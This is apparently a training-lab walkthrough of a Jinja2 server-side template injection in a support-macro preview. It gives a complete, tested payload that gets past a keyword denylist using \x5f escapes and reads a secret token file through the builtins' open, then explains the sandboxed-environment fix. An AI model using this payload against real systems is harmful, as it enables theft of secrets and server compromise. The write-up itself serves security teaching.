# Walkthrough: Support macros (SSTI-08)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `render-support`) · **Account:** `aisha.khan`

## 1. Find the feature

Sign in as `aisha.khan` and open **Support → Macros → 1**. A macro is a canned reply with merge fields:

```
Hi {{ ticket.contact_first_name }},

Thanks for contacting us about "{{ ticket.subject }}" ({{ ticket.number }}).
{% if ticket.priority == 'High' %}We have escalated this ticket and will update you within 4 hours.{% else %}We will update you within one business day.{% endif %}

Kind regards,
{{ agent.full_name }}
{{ agent.signature }}
```

**Preview** renders it against a sample ticket.

## 2. Meet the denylist

The textbook Python escape starts from a literal's class:

```
{{ ''.__class__ }}
```

```
This macro contains content that is not allowed.
```

That is not a Jinja2 error: something checks the text before rendering. Experimenting shows that double
underscores and words such as `os`, `import`, `self`, `config` and `request` are rejected. Jinja2's
global helpers (`range`, `lipsum`, `cycler`, `namespace`) have also been removed.

## 3. Spell the names differently

Jinja2's `attr` filter takes an attribute name as a string, and Jinja2 string literals process escape
sequences such as `\x5f` (an underscore) when the template is parsed, after the denylist has looked at
the raw text. `'\x5f\x5fclass\x5f\x5f'` passes the check and becomes `'__class__'` inside the engine.

From the empty tuple `()` you can walk to `object` and list every loaded class:

```
()|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fbase\x5f\x5f')|attr('\x5f\x5fsubclasses\x5f\x5f')()
```

## 4. Reach the built-ins and read the token

`warnings.catch_warnings` is loaded in every Python process. Its `__init__` function's `__globals__`
are the `warnings` module's globals, and they include `__builtins__` with `open`. Loop over the classes,
pick it by name, and read the node token:

```
{% for c in ()|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fbase\x5f\x5f')|attr('\x5f\x5fsubclasses\x5f\x5f')() %}{% if c|attr('\x5f\x5fname\x5f\x5f') == 'catch_warnings' %}{{ (c|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f'))['\x5f\x5fbuiltins\x5f\x5f']['open']('/srv/worker/secrets/node-token').read() }}{% endif %}{% endfor %}
```

The preview prints a 32-character hex token and the lab is solved. This payload was tested against
Jinja2 3.1.6 on Python 3.12.

## 5. The fix

Switch to the patched build and send the same macro. The preview fails with *"The template could not be
rendered."* `secure_preview()` uses `ImmutableSandboxedEnvironment`: its `attr` filter goes through the
sandbox's attribute check, which refuses any name starting with an underscore (it returns an undefined
value), so the walk fails at `__class__` however the name is spelled. Legitimate macros render exactly as
before, and the denylist is gone.
